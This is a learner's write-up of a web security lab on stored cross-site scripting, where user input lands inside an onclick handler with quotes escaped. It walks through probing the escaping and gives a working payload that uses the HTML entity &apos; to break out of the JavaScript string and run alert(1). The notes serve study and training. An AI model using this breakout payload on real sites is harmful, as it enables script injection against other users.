## Lab 20 : Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

Posted a comment, saw the `Website` block is storing inside a `href` tag then it's going to `onclick` event.

<img width="1000" height="700" alt="first-test" src="https://github.com/user-attachments/assets/9f0610d4-7463-456b-877e-4c4832c97a74" />

Then tested by putting a backslash and a `'` , like I did in previous labs.  
Gave `http://abc123\'` as input in website block.  
Saw total 3 backslashes there, the `'` is giving `\'` and the `\` giving two backslashes.

```html
<a id="author" href="http://abc123\\\'&lt;script&gt;" onclick="var tracker={track(){}};tracker.track('http://abc123\\\'&lt;script&gt;');">alice</a>
```

Then tried by putting some more backslashes if something happen.
Gave `http://abc123\\\\\'` as input in website block.

Saw it's actually multiplying no. of backslashes I'm giving times 2 and adding a extra backslash.

```html
<a id="author" href="http://abc123\\\\\\\\\\\'" onclick="var tracker={track(){}};tracker.track('http://abc123\\\\\\\\\\\'');">ram</a>
```

---

Now after seeing the solution , found it's using `&apos;` which means same as `'` (apostrophe).The semicolon (`;`) marks the end of an HTML/XML character entity so the parser knows where the entity name stops and normal text begins.  
As we need the `'` to exploit we need to use decoded value so that backslash doesn't come.

Gave `http://abc123&apos;` in website block.
In Inspect tab it will not show the decoded string, to see the actual decoded string go to `Console` in DevTools and give this command to see it.

<img width="1250" height="150" alt="decoded-value" src="https://github.com/user-attachments/assets/5f4b044a-bdbb-4744-ac6e-ffeaed8e3ada" />

Now gave this payload, we are actually giving `http://abc123'+alert(1)+'`
```text
http://abc123&apos;+alert(1)+&apos;
```

Used this as we know how it's storing in the `onclick` tracker, so our payload will finally execute in this way:

```html
tracker.track('http://abc123'+alert(1)+'');
```

In both ends of alert there is a string so we can do any arithmetic operation to validate it.
 
After clicking on the profile name of comment,our alert will show.
